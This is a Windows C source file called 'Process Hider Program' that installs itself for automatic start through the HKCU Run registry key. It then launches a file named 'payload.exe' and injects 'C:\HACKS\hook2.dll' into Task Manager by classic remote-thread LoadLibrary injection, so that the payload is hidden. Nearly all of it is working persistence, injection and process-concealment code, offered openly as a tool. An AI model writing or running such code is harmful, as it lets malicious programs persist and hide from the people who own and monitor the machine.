#define _CRT_SECURE_NO_WARNINGS

#include <Windows.h>
#include <TlHelp32.h>
#include <stdio.h>
#include <Psapi.h>
#include <winternl.h>

// NTAPI structures and functions
typedef NTSTATUS(NTAPI* PNtQueryInformationProcess)(
    HANDLE ProcessHandle,
    PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);


// Function to display PCB attributes
void DisplayProcessPCBInfo(DWORD processId) {
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processId);
    if (hProcess == NULL) {
        printf("[-] Failed to open process. Error: %d\n", GetLastError());
        return;
    }

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    PNtQueryInformationProcess NtQueryInformationProcess = 
        (PNtQueryInformationProcess)GetProcAddress(hNtdll, "NtQueryInformationProcess");

    if (NtQueryInformationProcess != NULL) {
        PROCESS_BASIC_INFORMATION pbi;
        NTSTATUS status = NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL);
        
        if (status >= 0) {
            printf("\n=== PCB Attributes for PID %d ===\n", processId);
            printf("ExitStatus: 0x%X\n", pbi.ExitStatus);
            printf("PebBaseAddress: 0x%p\n", pbi.PebBaseAddress);
            printf("AffinityMask: 0x%llx\n", pbi.AffinityMask);
            printf("BasePriority: %ld\n", pbi.BasePriority);
            printf("UniqueProcessId: %llu\n", pbi.UniqueProcessId);
            printf("InheritedFromUniqueProcessId: %llu\n", pbi.InheritedFromUniqueProcessId);
        } else {
            printf("[-] Failed to query process basic information. Status: 0x%X\n", status);
        }
    }

    // Get additional process information using Windows API
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS | TH32CS_SNAPTHREAD, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(PROCESSENTRY32);
        
        if (Process32First(hSnapshot, &pe)) {
            do {
                if (pe.th32ProcessID == processId) {
                    printf("Thread Count: %d\n", pe.cntThreads);
                    printf("Parent PID: %d\n", pe.th32ParentProcessID);
                    printf("Priority Base: %ld\n", pe.pcPriClassBase);
                    wprintf(L"Executable: %s\n", pe.szExeFile);
                    break;
                }
            } while (Process32Next(hSnapshot, &pe));
        }
        CloseHandle(hSnapshot);
    }

    // Get memory information
    PROCESS_MEMORY_COUNTERS pmc;
    if (GetProcessMemoryInfo(hProcess, &pmc, sizeof(pmc))) {
        printf("Page Fault Count: %lu\n", pmc.PageFaultCount);
        printf("Peak Working Set Size: %zu bytes\n", pmc.PeakWorkingSetSize);
        printf("Working Set Size: %zu bytes\n", pmc.WorkingSetSize);
        printf("Quota Peak Paged Pool Usage: %zu bytes\n", pmc.QuotaPeakPagedPoolUsage);
        printf("Quota Paged Pool Usage: %zu bytes\n", pmc.QuotaPagedPoolUsage);
        printf("Pagefile Usage: %zu bytes\n", pmc.PagefileUsage);
        printf("Peak Pagefile Usage: %zu bytes\n", pmc.PeakPagefileUsage);
    }

    CloseHandle(hProcess);
    printf("=== End of PCB Attributes ===\n\n");
}

// Function to inject DLL into target process
BOOL InjectDLL(DWORD targetPID, const char* dllPath) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID);
    if (hProcess == NULL) {
        printf("[-] Failed to open target process. Error: %d\n", GetLastError());
        return FALSE;
    }

    // Allocate memory in target process
    SIZE_T pathSize = strlen(dllPath) + 1;
    LPVOID pRemoteMemory = VirtualAllocEx(hProcess, NULL, pathSize, 
                                         MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (pRemoteMemory == NULL) {
        printf("[-] Failed to allocate memory in target process. Error: %d\n", GetLastError());
        CloseHandle(hProcess);
        return FALSE;
    }

    // Write DLL path to target process
    if (!WriteProcessMemory(hProcess, pRemoteMemory, dllPath, pathSize, NULL)) {
        printf("[-] Failed to write to target process memory. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, pRemoteMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    // Get LoadLibraryA address
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    LPTHREAD_START_ROUTINE pLoadLibraryA = (LPTHREAD_START_ROUTINE)GetProcAddress(hKernel32, "LoadLibraryA");

    if (pLoadLibraryA == NULL) {
        printf("[-] Failed to get LoadLibraryA address. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, pRemoteMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    // Create remote thread to load DLL
    HANDLE hRemoteThread = CreateRemoteThread(hProcess, NULL, 0, pLoadLibraryA, 
                                            pRemoteMemory, 0, NULL);
    if (hRemoteThread == NULL) {
        printf("[-] Failed to create remote thread. Error: %d\n", GetLastError());
        VirtualFreeEx(hProcess, pRemoteMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return FALSE;
    }

    // Wait for thread to complete
    WaitForSingleObject(hRemoteThread, INFINITE);

    // Check if DLL loaded successfully
    DWORD exitCode;
    GetExitCodeThread(hRemoteThread, &exitCode);
    
    if (exitCode == 0) {
        printf("[-] DLL may not have loaded correctly (thread exit code: 0)\n");
    }

    // Cleanup
    CloseHandle(hRemoteThread);
    VirtualFreeEx(hProcess, pRemoteMemory, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    printf("[+] DLL injected successfully into PID %d\n", targetPID);
    return TRUE;
}

// Function to find Task Manager process ID
DWORD FindTaskManagerPID() {
    DWORD taskmgrPID = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create process snapshot. Error: %d\n", GetLastError());
        return 0;
    }

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(PROCESSENTRY32W);

    if (Process32FirstW(hSnapshot, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"Taskmgr.exe") == 0) {
                taskmgrPID = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe));
    } else {
        printf("[-] Failed to enumerate processes. Error: %d\n", GetLastError());
    }

    CloseHandle(hSnapshot);
    return taskmgrPID;
}

// Function to set registry for auto-start
BOOL SetAutoStart(const char* programPath) {
    HKEY hKey;
    LONG result = RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL);

    if (result != ERROR_SUCCESS) {
        return FALSE;
    }

    result = RegSetValueExA(hKey, "ProcessHider", 0, REG_SZ, 
                           (const BYTE*)programPath, strlen(programPath) + 1);

    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

int main() {
    printf("=== Process Hider Program ===\n");

    // Set program to auto-start on boot
    char currentProgramPath[MAX_PATH];
    GetModuleFileNameA(NULL, currentProgramPath, MAX_PATH);
    
    if (SetAutoStart(currentProgramPath)) {
        printf("[+] Program set to auto-start on system boot\n");
    } else {
        printf("[-] Failed to set auto-start. Error: %d\n", GetLastError());
    }

    // Create child process (payload in this case)
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    char cmdLine[] = "payload.exe";

    printf("\n[+] Creating child process...\n");
    if (CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE, 
                       CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        printf("[+] Child process created successfully\n");
        printf("[+] Child Process ID: %d\n", pi.dwProcessId);
        printf("[+] Child Thread ID: %d\n", pi.dwThreadId);

        // Wait a bit for process to initialize
        Sleep(2000);

        // Display PCB attributes of child process
        DisplayProcessPCBInfo(pi.dwProcessId);

        // Close process and thread handles
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        printf("[-] Failed to create child process. Error: %d\n", GetLastError());
        return 1;
    }

    // Find and inject DLL into Task Manager
    printf("[+] Looking for Task Manager...\n");
    DWORD taskmgrPID = FindTaskManagerPID();
    
    if (taskmgrPID != 0) {
        printf("[+] Task Manager found with PID: %d\n", taskmgrPID);
        
        char dllPath[] = "C:\\HACKS\\hook2.dll";
        
        printf("[+] Attempting to inject DLL: %s\n", dllPath);
        
        if (InjectDLL(taskmgrPID, dllPath)) {
            printf("[+] Process hiding activated! payload.exe should now be hidden from Task Manager.\n");
        } else {
            printf("[-] DLL injection failed.\n");
        }
    } else {
        printf("[-] Task Manager not found. Please start Task Manager and run the program again.\n");
    }

    printf("\nPress any key to exit...");
    getchar();
    
    return 0;
}